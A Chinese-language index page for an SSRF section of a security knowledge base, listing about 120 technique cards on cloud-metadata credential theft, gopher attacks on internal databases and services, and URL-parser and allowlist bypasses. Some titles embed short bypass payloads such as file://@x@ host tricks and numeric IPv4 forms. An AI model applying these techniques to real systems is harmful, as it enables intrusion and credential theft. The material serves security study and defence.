# SSRF

## 这层是什么

SSRF、云元数据、协议利用与绕过。

## 允许放入

- 一个具体场景/技巧的蒸馏卡片（原理、触发条件、利用步骤、PoC、检测与防御）
- 该层技术的总览、术语、前置知识、目录导航
- 经过核对的攻防思路与最小复现片段

## 不允许放入

- CVE 详情与版本清单（统一放 cve/）
- 安全资讯、招聘、活动、纯新闻
- 未提炼的原文转载、长段摘录
- 与主题无关的工具安装教程

## 子目录

- （暂无子目录；新增场景卡直接放在本目录）

## 场景索引

<!-- AUTO-INDEX:START -->
| 卡片 | 状态 | 置信度 | 更新时间 |
|---|---|---|---|
| [AI 推理 API model 参数被当作 URL 拉取：回显式 SSRF 打内网 Dashboard、K8s API 与云元数据](web-generic-ssrf-ai-inference-model-param-url-ssrf.md) | verified | low | 2026-11-06 |
| [Alibaba Sentinel Dashboard 集群状态接口 /cluster/state_single 未限制内网地址导致有回显 SSRF](sentinel-dashboard-cluster-state-single-ssrf.md) | verified | high | 2026-11-08 |
| [Apache CGI 响应头 CRLF 注入改 Content-Type 为 proxy:URL：从服务器本机发起内部 SSRF，绕过 Allow from 127.0.0.1 打本地 CGI 命令注入](web-generic-ssrf-apache-cgi-content-type-proxy-localhost-bypass-cmd-injection.md) | verified | medium | 2026-12-10 |
| [Apache CXF Aegis DataBinding xop:Include href 未校验：file:// 任意文件读取与 SSRF（CVE-2024-28752）](web-generic-ssrf-apache-cxf-aegis-xop-include-file-read.md) | verified | high | 2026-11-05 |
| [Apache HttpComponents URIBuilder 4.5.1 不校验 raw URI 以 / 开头：请求行 @host 与 backend host 拼成 userinfo@host，反向代理改连攻击者主机](web-generic-ssrf-cracking-the-lens-uribuilder-raw-uri-userinfo-bypass.md) | verified | medium | 2026-11-16 |
| [Apache ServiceComb Service-Center /testSchema/ SSRF：X-InstanceIP 拼接目标地址并回显响应（CVE-2023-44313）](web-generic-ssrf-servicecomb-service-center-testschema-instanceip.md) | verified | high | 2026-11-12 |
| [API Playground 代理型 SSRF 的 host 逃逸链：uri 模板的 segments 用 ../ 遍历同域端点，再借同域 30x 跳转 + 开放重定向转跳到任意外部地址](web-generic-ssrf-path-traversal-redirect-chain-host-escape.md) | verified | high | 2026-12-17 |
| [Axios mergeConfig 继承原型污染 headers：CRLF 请求拆分转 SSRF 读云元数据（CVE-2026-40175）](web-generic-ssrf-axios-mergeconfig-prototype-header-crlf.md) | verified | medium | 2026-11-05 |
| [Cerebro /rest/request 回显 SSRF：请求体 host/path 由客户端指定，服务端代发任意 HTTP 请求](web-generic-ssrf-cerebro-rest-request-host-path.md) | verified | medium | 2026-11-11 |
| [CFITSIO EFS HTTP Driver SSRF 并把响应落盘为可读文件](web-generic-ssrf-cfitsio-efs-http-outfile-response.md) | verified | high | 2026-11-05 |
| [Chainlit < 2.9.4 /project/element 自定义元素 url 被 SQLAlchemy 数据层直接 GET：认证用户 SSRF 读云元数据并回显](web-generic-ssrf-chainlit-custom-element-url-fetch-ssrf.md) | verified | high | 2026-11-06 |
| [ClickHouse SQL 注入经 url() 表函数多步中继：盲读内网 API + INSERT INTO FUNCTION url() 构造 POST 上传](web-generic-ssrf-clickhouse-sqli-url-function-multistep-relay.md) | verified | medium | 2026-11-12 |
| [ClickHouse url()/s3()/hdfs() 表函数 SSRF：探测内网服务与读取云元数据](web-generic-ssrf-clickhouse-url-s3-hdfs-cloud-metadata.md) | verified | high | 2026-11-05 |
| [Cloudflare Pages 白名单绕过 + 浏览器 SSRF：让 bot 以 pages.dev 页面打内网服务](web-generic-ssrf-bot-pages-dev-allowlist-internal-service.md) | verified | high | 2026-11-06 |
| [Cloudflare WAF 直连源站绕过 + URL 参数 LFI/SSRF：Nginx 缓存 HIT 返回空时给 SSRF URL 末尾加 ? 使缓存 MISS，读 169.254.169.254 identity-credentials 拿 AWS 临时凭据](web-generic-ssrf-origin-ip-direct-waf-bypass-cache-query-miss-imds-identity-credentials.md) | verified | high | 2026-12-16 |
| [Consul /v1/agent/check/register 健康检查 SSRF：HTTP 检查回显云 IAM 临时凭据，响应过长被截断](web-generic-ssrf-consul-agent-check-register-iam-credentials.md) | verified | high | 2026-11-11 |
| [CordysCRM 第三方集成测试/编辑接口 URL 未校验：MAXKB 与 DataEase 配置分支均可触发服务端 SSRF](web-generic-ssrf-cordyscrm-thirdparty-integration-url.md) | verified | high | 2026-11-05 |
| [Couchbase N1QL cURL() 函数 SSRF：注入子查询内向任意 URL 发 HTTP 请求（OOB 验证），可用于内网与云元数据](web-generic-ssrf-couchbase-n1ql-curl-function.md) | verified | high | 2026-11-20 |
| [Cracking the Lens 盲 SSRF 探测：向请求行与 Referer/Client-IP/X-Forwarded-* 等隐藏攻击面注入 Collaborator 域名并用回连关联](web-generic-ssrf-cracking-the-lens-hidden-header-request-line-probe.md) | verified | medium | 2026-11-16 |
| [Crawl4AI /crawl/stream 未授权 SSRF：流式端点绕过 validate_url_destination（CVE-2026-57573）](web-generic-ssrf-crawl4ai-stream-endpoint-unauth.md) | verified | high | 2026-11-05 |
| [Cscms 4.2 后台采集功能 cjurl 参数经 Caiji::str/htmlall 进 curl_exec：多处采集调用点均可 SSRF](web-generic-ssrf-cscms-admin-collect-cjurl-curl.md) | verified | high | 2026-11-16 |
| [curl 重定向状态码方法语义：301/302/303 转 GET、307/308 保留方法与 body，把受限 SSRF 变成内网 POST](web-generic-ssrf-curl-307-308-method-preserve-internal-post.md) | verified | high | 2026-11-13 |
| [DedeCMS tags.php dopost=save 伪造 _FILES[lsa][tmp_name] 为 URL：getimagesize 远程请求形成 SSRF，打仅 127.0.0.1 可访问的接口写 webshell](web-generic-ssrf-dedecms-tags-php-fake-files-tmpname-getimagesize.md) | verified | medium | 2026-12-21 |
| [DeepAudit LLM 配置 API BASE URL 无校验：服务端向任意地址 POST /chat/completions（盲 SSRF）](web-generic-ssrf-deepaudit-llm-base-url-chat-completions.md) | verified | medium | 2026-11-06 |
| [Dify <= 1.16.1 未授权 SSRF：remote-files/upload 在登录校验前拉取任意 URL](web-generic-ssrf-dify-remote-files-upload-unauth.md) | verified | high | 2026-11-05 |
| [Directus CVE-2026-61835：文件导入用 0.0.0.0 绕过 IMPORT_IP_DENY_LIST 访问本机](web-generic-ssrf-directus-cve-2026-61835-zero-ip-bypass.md) | verified | high | 2026-11-05 |
| [Directus Webhook Flow 匿名触发 request 操作以系统身份发起 SSRF](web-generic-ssrf-directus-anonymous-webhook-flow-request.md) | verified | high | 2026-11-05 |
| [Directus 默认 IMPORT_IP_DENY_LIST 不覆盖私有网段：文件导入 SSRF 打 Docker 网关、宿主机与同网服务](web-generic-ssrf-directus-private-network-denylist-gap.md) | verified | high | 2026-11-05 |
| [Directus 默认 IMPORT_IP_DENY_LIST 只拦 AWS metadata，国产云 metadata 经文件导入直通](web-generic-ssrf-directus-default-denylist-domestic-cloud-metadata.md) | verified | high | 2026-11-05 |
| [Discuz dreferer 退出跳转的 referer 主机校验绕过：http://HTTP_HOST#@target 被 parse_url 判为本站、被 curl 跟随 Location 时按 @ 连 target，把同站 301 变成任意地址跳转](web-generic-ssrf-discuz-dreferer-logout-referer-fragment-at-parse-url-curl-bypass.md) | verified | high | 2026-12-19 |
| [Discuz! X3.4 前台 imgcropper 的 cutimg 协议相对 URL 进 dfsockopen：scheme 为空被 curl 拼成 http://:// 落到 127.0.0.1:80，再借 logout referer 301 跳转与 #@ 解析差异打成任意地址 SSRF](web-generic-ssrf-discuz-x34-imgcropper-cutimg-dfsockopen-loopback-referer-ssrf.md) | verified | high | 2026-12-19 |
| [Django /users/doHttp 通用转发 SSRF：url + request_type + params 读取内网 HTTP 服务](web-generic-ssrf-django-dohttp-url-forward.md) | verified | high | 2026-11-07 |
| [DynamoDB 数据投毒驱动 pd4ml HTML 转 PDF：attachment 标签 file:// 协议以 root 身份读取任意文件](web-generic-ssrf-pd4ml-attachment-file-read-dynamodb-poison.md) | verified | high | 2026-11-08 |
| [Edge Side Include（ESI）注入：代理解析用户输入中的 esi:include 造成 SSRF，借 $(HTTP_COOKIE) 变量把含 HttpOnly 的 Cookie 外带到攻击者 URL（Squid3/Varnish/Fastly/Akamai ETS/Node 能力矩阵与 ESI_DISABLE_XML_CHECK 变体）](web-generic-ssrf-esi-include-vars-cookie-exfil-proxy-matrix.md) | verified | high | 2026-12-15 |
| [EIS 办公平台 third/template Service.aspx：link 参数直拼 URL 导致前台盲 SSRF](web-generic-ssrf-eis-service-aspx-link-ssrf.md) | verified | high | 2026-11-05 |
| [Emissary CVE-2021-32639：/RegisterPeer.action 与 /AddChildDirectory.action 把 targetDir/directoryName 交给 Namespace.lookup 发起出站 HTTP（SSRF）](web-generic-ssrf-emissary-cve-2021-32639-registerpeer-directory-lookup.md) | verified | high | 2026-11-17 |
| [FE 系统 ProxyServletUtil url 参数直入 new URL/openConnection：有回显 SSRF 读取内网 HTTP 响应](web-generic-ssrf-fe-proxyservletutil-url-echo.md) | verified | high | 2026-11-05 |
| [FFmpeg HLS 播放列表任意文件读取：m3u8 各段拼接后按首个 .txt 段名探测成文本，终端渲染把本地文件内容打进输出](web-generic-ssrf-ffmpeg-hls-txt-segment-terminal-file-read.md) | verified | medium | 2026-12-22 |
| [FFmpeg 转码任意文件读取：AVI 的 GAB2 字幕块内嵌 m3u8，用 /dev/zero 全零密钥与可控 IV 解密出 XBIN 文件头，把本地文件编入转码产物](web-generic-ssrf-ffmpeg-avi-gab2-m3u8-xbin-file-read.md) | verified | high | 2026-12-22 |
| [Flask SSRF 读腾讯云实例元数据取 MAC 反推 uuid.getnode 密码，X-HTTP-Method-Override 头设 PUT 绕过 nginx 禁 PUT，urllib.unquote 加 os.path.join 路径穿越写 .ssh/authorized_keys 登 SSH](web-generic-ssrf-tencent-metadata-mac-uuid-getnode-put-override-authorized-keys.md) | verified | high | 2026-12-19 |
| [Flask 图片代理 /api/proxyimage SSRF 套娃：内层请求自身打 127.0.0.1 拿只给 localhost 附加的 X-Localhost-Token 响应头](web-generic-ssrf-image-proxy-nested-localhost-header-leak.md) | verified | high | 2026-12-18 |
| [GitLab CI lint 未授权 SSRF：include remote 让服务端请求任意 URL（CVE-2021-22214）](web-generic-gitlab-cve-2021-22214-ci-lint-include-remote-ssrf.md) | verified | medium | 2026-11-15 |
| [GitLab 自带 Prometheus redis_exporter 未授权 /scrape 转储 Redis 键](web-generic-ssrf-gitlab-prometheus-redis-exporter-scrape-key-dump.md) | verified | high | 2026-11-18 |
| [GitLab 项目导入 git:// URL 注入 Redis：resque 投递 GitlabShellWorker class_eval 执行命令](web-generic-ssrf-gitlab-git-url-crlf-redis-resque-rce.md) | verified | medium | 2026-11-18 |
| [Go idna 尾分隔符构造绕过 SSRF 黑名单访问回环地址](web-generic-ssrf-golang-idna-ascii-punycode-blacklist-bypass.md) | verified | high | 2026-11-04 |
| [gopher SSRF 伪造 FastCGI：PHP_VALUE 注入 auto_prepend_file 执行任意代码](web-generic-ssrf-gopher-fastcgi-fpm-auto-prepend.md) | verified | high | 2026-11-05 |
| [gopher SSRF 打 uWSGI 原生协议 socket：UWSGI_FILE 魔术变量把可控文件当 WSGI 应用加载（exec:// 直接执行命令），UWSGI_APPID 绕过挂载限制，512 字节限制下手算包头长度](web-generic-ssrf-gopher-uwsgi-protocol-uwsgi-file-appid-rce.md) | verified | high | 2026-12-19 |
| [Gopher SSRF 打内网 Flask：构造 POST 到 render_template_string 的 name 参数，SSTI 读环境变量拿 flag](web-generic-ssrf-gopher-internal-flask-ssti-env-read.md) | verified | high | 2026-11-06 |
| [Gopher SSRF 打内网 MySQL：tcpdump 抓取真实客户端会话原始字节，URL 编码后经 gopher 重放执行 SQL 读取账号](web-generic-ssrf-curl-gopher-mysql-tcpdump-replay.md) | verified | medium | 2026-11-14 |
| [gopher SSRF 直连内网 gRPC（明文 HTTP/2）：伪造 CheckHealth 一元调用，ip/port 拼入 sh -c 的 nc 命令注入](web-generic-ssrf-gopher-grpc-cleartext-checkhealth-command-injection.md) | verified | medium | 2026-12-10 |
| [gopher 直连 MSSQL 1433：URL 编码 TDS 报文经 SSRF 盲打，INSERT 子查询把数据写回业务表再读页面外带](web-generic-ssrf-gopher-mssql-tds-blind-insert.md) | verified | medium | 2026-12-18 |
| [Grafana 数据源配置 SSRF：admin/弱口令下用 grafana-ssrf 添加数据源，读取云 IAM 临时凭据](web-generic-ssrf-grafana-datasource-iam-credentials.md) | verified | high | 2026-11-11 |
| [GraphQL importPaste 的 host 参数未做内网校验：服务端按用户提供的 URL 发起请求，DNSLog 确认 SSRF](web-generic-ssrf-graphql-importpaste-host.md) | verified | high | 2026-11-11 |
| [HAProxy 按 Host 路由却不解析 Absolute-URI：请求行 http://other/ 原样转发，后端 Apache 按请求行主机解析（@evil.com 成 userinfo）改连任意主机](web-generic-ssrf-haproxy-absolute-uri-apache-host-routing.md) | verified | medium | 2026-12-17 |
| [hassio.addon_stdin 的 addon 参数未校验：路径穿越改写 Supervisor API 路径，借其 Bearer 令牌调用任意端点并注入 addon 命令](web-generic-ssrf-hassio-addon-stdin-path-traversal-supervisor.md) | verified | high | 2026-11-11 |
| [Havoc C2 teamserver 未授权 SSRF：伪造 Demon agent 注册报文，滥用 COMMAND_SOCKET 端口转发指令发起任意 TCP 连接并读写](web-generic-ssrf-havoc-teamserver-demon-agent-socket-rportfwd.md) | verified | high | 2026-12-12 |
| [Hawtio <2.5.0 ProxyServlet 白名单默认仅 localhost 且不限端口协议：未授权 /proxy/ 代理本机服务 SSRF（CVE-2019-9827）](web-generic-ssrf-hawtio-proxy-localhost-whitelist.md) | verified | high | 2026-12-14 |
| [hidden 元素搜索工具 SSRF：expression 正则参数可控（默认匹配 hidden 标签），先用默认匹配发现隐藏的 flag 文件路径，再 file:// 读该文件并改 /前缀.*/ 正则直接回显](web-generic-ssrf-hidden-element-finder-expression-regex-file-read.md) | verified | medium | 2026-12-20 |
| [Host 头 SSRF 串联远程下载落盘 Web 目录：从 request.getServerName() 到 JSP GetShell](web-generic-ssrf-host-header-getservername-download-webroot-rce.md) | verified | high | 2026-11-05 |
| [Host 头路由型 SSRF：负载均衡按可控 Host 转发到内网并访问管理面板](web-generic-ssrf-host-header-routing-ssrf.md) | verified | high | 2026-11-05 |
| [HTTP Referer 回访 + DNS 重绑定：请求分析服务的 headless Chrome 回访 Referer URL，页面内把域名重绑定到 AWS 元数据 169.254.169.254 窃取 IAM 临时凭证](web-generic-ssrf-referer-callback-headless-chrome-dns-rebinding-aws-metadata.md) | verified | medium | 2026-12-20 |
| [ICPAS php/rj_get_token.php 与 rj_calllist.php 的 URL 未限制协议：file:// 本地文件读取与内网 SSRF](web-generic-ssrf-icpas-rj-get-token-file-scheme.md) | verified | low | 2026-11-07 |
| [J2eeFAST 集成 UEditor catchimage：source[] URL 未限制，十进制 IP 绕过 catcherLocalDomain 触发 SSRF](web-generic-ssrf-j2eefast-ueditor-catchimage.md) | verified | medium | 2026-11-05 |
| [Java SSRF 校验的 DNS 重绑定绕过：InetAddress 校验与 HttpURLConnection 连接两次解析，TTL=0 域名首答公网 IP 再答 127.0.0.1（需先使 Java DNS 地址缓存 TTL 为 0）](web-generic-ssrf-java-dns-rebinding-ttl-zero-double-resolution.md) | verified | high | 2026-12-22 |
| [Java URL/URLConnection SSRF 协议面：new URL(url).openStream() 按 sun.net.www.protocol 走全协议，file:// 直接任意文件读取；gopher 不可用且 302 重定向要求协议一致](web-generic-ssrf-java-url-openstream-file-scheme-protocol-surface.md) | verified | high | 2026-12-22 |
| [Java URLConnection 协议黑名单绕过：URL 构造器剥离前导 `url:`，用 `url:file://` 绕过 `^(file|netdoc|jar|ftp|mailto)` 校验实现任意文件读取与目录列举](web-generic-ssrf-java-url-prefix-protocol-blacklist-bypass-file-read.md) | verified | high | 2026-11-20 |
| [Java 头像 URL 用 file:// 的 URL fragment 绕过图片后缀白名单：任意文件读取与 InnoDB 表空间取 flag](web-generic-ssrf-java-file-url-fragment-suffix-avatar-read.md) | verified | medium | 2026-12-13 |
| [Jira OAuth 插件 icon-uri 的 consumerUri 未授权 SSRF（CVE-2017-9506）：Shodan 用 X-AUSERNAME: anonymous 测绘公网实例，直读云元数据](web-generic-ssrf-jira-oauth-icon-uri-consumeruri-ssrf.md) | verified | medium | 2026-12-18 |
| [JSmol2WP WordPress 插件 < 1.07 未授权 SSRF：jsmol.php 的 query 参数经 getRawDataFromDatabase 拉取任意资源，php://filter 直读 wp-config.php](web-generic-ssrf-jsmol2wp-wordpress-plugin-query-ssrf-wp-config.md) | verified | medium | 2026-12-18 |
| [jspxcms 采集接口 fetch_url.do 的 url 参数直接请求并回显：可读内网资源的 SSRF 代理](web-generic-ssrf-jspxcms-collect-fetch-url-response.md) | verified | high | 2026-11-16 |
| [Kong Admin API 未授权访问（CVE-2020-11710）：添加 Service/Route 把网关变成可回显 SSRF，并可改写上游实现流量劫持](web-generic-ssrf-kong-admin-api-unauth-service-route-proxy.md) | verified | high | 2026-12-13 |
| [Langflow API Request / URL 组件只校验 URL 格式：工作流运行者经 httpx/RecursiveUrlLoader 触发内网 SSRF（CVE-2025-68477）](web-generic-ssrf-langflow-api-request-url-component-ssrf.md) | verified | high | 2026-11-06 |
| [libcurl 重建 file:// URL 时丢弃 query/fragment：追加后缀的下载点用 file:///flag.php?.jpg 仍读 flag.php，而 file_get_contents 同 payload 失败](web-generic-ssrf-libcurl-file-scheme-query-drop-vs-file-get-contents.md) | verified | medium | 2026-12-14 |
| [LobeChat botMessage 附件 fetchUrl 裸 fetch：任意注册用户经四个 bot 平台发起盲 SSRF](web-generic-ssrf-lobechat-botmessage-attachment-fetchurl.md) | verified | high | 2026-11-05 |
| [LyLme Spage get_head/get_curl 未校验 URL 的盲 SSRF：用响应时间侧信道探测内网主机与端口](web-generic-ssrf-lylme-get-head-curl-blind-timing.md) | verified | high | 2026-11-11 |
| [Markdown 转 docx 的图片抓取未限制本地路径：绝对路径/file:// 把任意文件嵌入 word/media](web-generic-ssrf-docx-converter-image-local-file-read.md) | verified | high | 2026-11-06 |
| [MetInfo v6.1.0 内置旧版 UEditor catchimage SSRF：source[] 走 saveRemote，http://127.0.0.1:80/?.jpg 绕过校验，get_headers 当端口探测 oracle](web-generic-ssrf-metinfo-ueditor-catchimage-getheaders-port-oracle.md) | verified | medium | 2026-12-20 |
| [MicroStrategy taskProc shortURL 只校验 tinyurl 域名且跟随 302：未授权回显型 SSRF 探测内网并在目标域渲染钓鱼页](web-generic-ssrf-microstrategy-shorturl-tinyurl-allowlist-echo.md) | verified | high | 2026-11-22 |
| [MicroStrategy validateUsherConfigTask：serverURL 校验函数自己发 HTTPS 请求，未授权盲 SSRF 打内网，同 SDK 门户可读 AWS user-data](web-generic-ssrf-microstrategy-usher-serverurl-validation-blind.md) | verified | high | 2026-11-22 |
| [MinIO /minio/webrpc LoginSTS 未授权 SSRF 打内网 Docker API 2375，remote build 加载外部 Dockerfile 逃逸](web-generic-ssrf-minio-webrpc-loginsts-docker-build-escape.md) | verified | high | 2026-11-08 |
| [miniProxy 的 URL scheme 检查绕过：构造 URL 走到 Location 跳转分支，把 SSRF 客户端重定向为 gopher:// 打 MSSQL](web-generic-ssrf-miniproxy-scheme-check-location-gopher.md) | verified | low | 2026-12-18 |
| [MIP 建站系统后台 ApiAdminDomainSettings/urlPost 的 postAddress 直入 cURL：file:// 协议读任意文件与内网 SSRF](web-generic-ssrf-mip-cms-admin-urlpost-postaddress-curl-file-read.md) | verified | medium | 2026-12-14 |
| [nbnbk 商城两处未授权 SSRF：getFileBinary 的 file_get_contents($_REQUEST[url]) 回显任意文件/内网响应，curl_upload_image 盲 POST 到任意 url](web-generic-ssrf-nbnbk-getfilebinary-curl-upload.md) | verified | high | 2026-11-16 |
| [Nginx internal 位置可被 rewrite ... last 触达：外部路径经 rewrite ^/(.*)/some$ /$1/ last 变成内部请求，命中 internal location 的变量 proxy_pass $proxy_proto://$proxy_host/$proxy_path 由攻击者控制代理由主机形成 SSRF](web-generic-ssrf-nginx-internal-location-rewrite-variable-proxy-pass.md) | verified | medium | 2026-12-20 |
| [Nginx 反向代理 proxy_pass 目标使用请求可控变量（location 正则捕获 $1 拼入 http://$1）：把路径改成内网 IP:端口即由 nginx 发起 SSRF](web-generic-ssrf-nginx-proxy-pass-variable-regex-capture-host.md) | verified | medium | 2026-12-16 |
| [Node.js URL 模板拼接 SSRF：端口尾接数字、@ userinfo 改写 host、%0d%0a 解析剥离三种逃逸](web-generic-ssrf-node-url-template-port-userinfo-crlf-bypass.md) | verified | high | 2026-11-15 |
| [OA GetRawFile 接口仅黑名单过滤 url 参数，导致 SSRF 读取内网 HTTP 响应](web-generic-ssrf-oa-getrawfile-weak-blacklist.md) | verified | high | 2026-11-05 |
| [OTCMS <= V7.46 /admin/read.php mudi=announContent：url 经 ReqUrl::UseCurl 后回显响应，非盲 SSRF 读内网服务 banner（CVE-2024-57252）](web-generic-ssrf-otcms-announcontent-curl-response-reflect.md) | verified | high | 2026-12-11 |
| [OTCMS 后台两处盲 SSRF：QrReader 的 file_get_contents(img) 与 ReqUrl 的 curl_setopt(signalUrl)，以响应延迟探测内网端口](web-generic-ssrf-otcms-qrreader-curl-intranet-probe.md) | verified | high | 2026-11-12 |
| [PHP curl SSRF 后缀白名单被 302 重定向旁路：默认 REDIR_PROTOCOLS 放行 dict/gopher 等，仅默认禁 file/scp](web-generic-ssrf-curl-redirect-protocol-surface-suffix-whitelist-bypass.md) | verified | high | 2026-11-13 |
| [PHP curl SSRF 正则黑名单绕过：把 IPv4 写成整数/十六进制/八进制（167772163、0x0A000003、01200000003）或点分混合形式，curl 仍解析为真实内网地址](web-generic-ssrf-php-regex-blacklist-ipv4-numeric-notation-bypass.md) | verified | medium | 2026-12-21 |
| [PHP fsockopen SSRF：dict 探测端口后用 gopher 发送原始 MySQL 协议包执行 SQL](web-generic-ssrf-fsockopen-gopher-mysql-raw-protocol.md) | verified | high | 2026-11-06 |
| [PHP ftp:// 封装器 proxy 上下文 + URL 路径 CRLF 注入：绕过 http/file 协议黑名单向本机 HTTP 服务走私请求](web-generic-ssrf-php-ftp-proxy-crlf-request-smuggling.md) | verified | high | 2026-12-13 |
| [PHP parse_url 单斜杠 URL 使 host=null 绕过校验，curl_exec 按原始串回环请求读本地文件](web-generic-ssrf-php-parse-url-null-host-curl-loopback-read.md) | verified | high | 2026-11-08 |
| [PHP readfile 图片代理的 explode('.') 末段白名单绕过：把 .png 放进查询串末尾即通过扩展名检查并 SSRF 任意目标](web-generic-ssrf-php-readfile-explode-extension-whitelist-query-suffix-bypass.md) | verified | high | 2026-12-22 |
| [PHP SSRF 私网校验绕过：parse_url 按最后一个 @ 取公网 host，libcurl 按首个 @ 连内网（多 @ userinfo 解析差异）](web-generic-ssrf-php-parse-url-libcurl-multi-at-differential.md) | verified | high | 2026-11-14 |
| [PHP URL 校验 SSRF 绕过：compress.zlib://data:@127.0.0.1/plain;base64 嵌套 wrapper，userinfo 满足 host 校验并返回任意内容](web-generic-ssrf-php-compress-zlib-data-wrapper-userinfo-host-bypass.md) | verified | medium | 2026-12-14 |
| [PHP 友链预览 SSRF 两层校验不一致：换行把 FILE:// 藏到第二行 + 大写 scheme 绕过过滤读取本地文件](web-generic-ssrf-php-preview-line-case-filter-lfi.md) | verified | high | 2026-11-07 |
| [PHP 请求头门禁 + base64 解码 URL 直接 curl_exec：伪造 Authorization/X-Oss-Pub-Key-Url 触发 SSRF](web-generic-ssrf-php-header-gated-base64-curl-exec.md) | verified | high | 2026-11-11 |
| [POSCMS down_file 的 file 参数经 dr_catcher_data 无协议限制 SSRF：file:// 读本地文件；URL 末尾加 #. 让 strrchr 取到空扩展名，绕过 .php 拦截读 config/system.php 泄 SYS_KEY](web-generic-ssrf-poscms-downfile-dr-catcher-data-file-protocol-extension-bypass.md) | verified | medium | 2026-12-16 |
| [PublicCMS /api/method/getHtml SSRF：appToken 调用任意 HTTP 并回显页面/时延探测内网端口](web-generic-ssrf-publiccms-method-gethtml-apptoken.md) | verified | high | 2026-11-07 |
| [Puppeteer 截图 SSRF：String.includes 主机校验被 file:// 空 host 绕过，view-source: 取源码、Range 头分片读大文件](web-generic-ssrf-puppeteer-screenshot-host-includes-empty-file-view-source-range.md) | verified | medium | 2026-12-19 |
| [Python CMS 服务端 URL 抓取 SSRF 审计与黑盒测试清单：协议/端口 fuzz、畸形 IP、循环重定向、DNS 解析到内网、重定向中 DNS 解析到内网](web-generic-ssrf-python-cms-audit-blackbox-test-checklist.md) | verified | medium | 2026-12-22 |
| [Python urlparse 与 urllib 的主机解析分歧：带空格的 `http://google.com# @内网主机` 让过滤端看到 google.com，urllib 实际请求被禁的内网主机](web-generic-ssrf-python-urlparse-urllib-space-fragment-userinfo-differential.md) | verified | medium | 2026-12-21 |
| [Python urlparse 与 urllib3 反斜杠解析分歧绕过域名后缀白名单 SSRF](web-generic-ssrf-python-urlparse-urllib3-backslash-bypass.md) | verified | high | 2026-11-04 |
| [Python urlsplit/urlunsplit 重组把 //path 提升为 netloc：绕过 host 校验并以 file:// 读取本地文件](web-generic-ssrf-python-urlunsplit-path-to-netloc-promotion-file-read.md) | verified | high | 2026-12-14 |
| [Python2 urllib local_file: 协议绕过 file 前缀黑名单（CVE-2019-9948）：SSRF/LFI 参数下读本地文件与 /proc/self/cwd 路径定位](web-generic-ssrf-python2-urllib-local-file-scheme-bypass.md) | verified | high | 2026-12-15 |
| [Qards WordPress 插件 html2canvasproxy.php 的 url 参数未过滤：未授权代理任意 URL 的 SSRF](web-generic-ssrf-qards-wordpress-html2canvasproxy-url.md) | verified | low | 2026-12-18 |
| [Rebuild FileDownloader read-raw/proxy-download 未授权 SSRF：url 参数经 OkHttp 代发并回显响应](web-generic-ssrf-rebuild-filedownloader-readraw-proxydownload.md) | verified | high | 2026-11-12 |
| [Selenium Grid 未授权 /wd/hub 新建会话回显 SSRF：Remote WebDriver 访问内网 URL 或 file:/// 并读 page_source](web-generic-ssrf-selenium-grid-remote-webdriver-file-read.md) | verified | medium | 2026-11-11 |
| [Slack SSRF 双入口：[::]（IPv6 未指定地址）主机名绕过内网 IP 黑名单；Slash Commands 禁用 IPv6 地址后改用自己服务器的 302 Location 重定向到 http://[::]:port/ 再绕过，Event Subscriptions 的 url_verification 响应体回显同样泄露 SSH/SMTP banner](web-generic-ssrf-slack-ipv6-unspecified-address-redirect-bypass.md) | verified | high | 2026-12-17 |
| [SPARQL SERVICE 子句 SSRF：查询引擎代服务端请求任意 URL](web-generic-ssrf-sparql-service-clause.md) | verified | high | 2026-11-05 |
| [Splash 渲染服务 render.html 未鉴权带回显 SSRF：POST 透传内网 Docker Remote API 2375，创建挂载宿主 /etc 的容器写 crontab 获取 root](web-generic-ssrf-splash-render-html-post-docker-api-etc-crontab-root.md) | verified | high | 2026-12-22 |
| [Spring MVC actionDownloadFile 未校验 url 参数：HttpEngine.downloadFromUrl 回显式 SSRF](web-generic-ssrf-spring-actiondownloadfile-httpengine-response-stream.md) | verified | high | 2026-11-06 |
| [SSRF + gopher 爆破内网 FTP 口令：抓取 USER/PASS/QUIT 最小会话双重编码，Burp Intruder 按 230 Login successful 判定](web-generic-ssrf-gopher-ftp-bruteforce-intruder.md) | verified | high | 2026-12-14 |
| [SSRF + 内网 LFI 读 redis.conf 取 requirepass，再经 gopher AUTH pipeline 写 webshell](web-generic-ssrf-redis-lfi-requirepass-gopher-auth-write-shell.md) | verified | high | 2026-11-17 |
| [SSRF gopher 分阶段完成 Redis 主从复制 RCE：VPS 模拟恶意 master 下发 .so，slaveof→module load→执行命令三段请求](web-generic-ssrf-gopher-staged-redis-master-slave-module-rce.md) | verified | medium | 2026-12-14 |
| [SSRF gopher 直连 PostgreSQL 5432：手写 Startup/Query/Termination 消息（长度字段、hex 编码）执行任意 SQL](web-generic-ssrf-gopher-postgresql-startup-query-termination.md) | verified | high | 2026-11-21 |
| [SSRF host 白名单只看解析出的 host：用 file://@x@<白名单域名>/./../var/www/html/flag.php 让 host 仍是白名单串过校验，file:// 流却按路径读本地文件](web-generic-ssrf-file-scheme-at-userinfo-whitelist-host-local-read.md) | verified | medium | 2026-12-20 |
| [SSRF 主机黑名单大小写绕过 + ftp:// 凭据链：复用「URL 上传」接口读取内部页面、FTP 文件与 SSH 私钥](web-generic-ssrf-host-case-blacklist-ftp-credential-file-read.md) | verified | high | 2026-11-16 |
| [SSRF 代理扫描 localhost 端口发现内网备份页泄露 Tomcat manager 凭据：wfuzz 端口扫描 + WAR 部署 getshell](web-generic-ssrf-localhost-port-scan-internal-backup-tomcat-cred-war-rce.md) | verified | high | 2026-12-16 |
| [SSRF 协议黑名单只匹配小写字面量：Gopher:// 大小写与 gopher:/{/host:port} 分隔符变体绕过，恢复任意 TCP 报文能力](web-generic-ssrf-scheme-filter-case-and-delimiter-variant-bypass.md) | verified | high | 2026-11-08 |
| [SSRF 原始 TCP 通道完成 WebSocket 升级：打 C2 teamserver 本机管理接口触发授权 RCE 的组合链](web-generic-ssrf-c2-teamserver-websocket-upgrade-auth-rce.md) | verified | medium | 2026-12-12 |
| [SSRF 只允许 parse_url host 为 localhost/127.0.0.1 且不限 scheme：file:/// 因 host=NULL 被拒，改 file://localhost/<绝对路径> 过校验并由 curl 读本机源码与配置](web-generic-ssrf-localhost-host-check-file-localhost-local-file-read.md) | verified | medium | 2026-12-21 |
| [SSRF 域名白名单绕过：白名单域上的开放重定向跳到任意目标（通配子域可配合子域名接管）](web-generic-ssrf-allowlist-domain-open-redirect-bypass.md) | verified | low | 2026-12-18 |
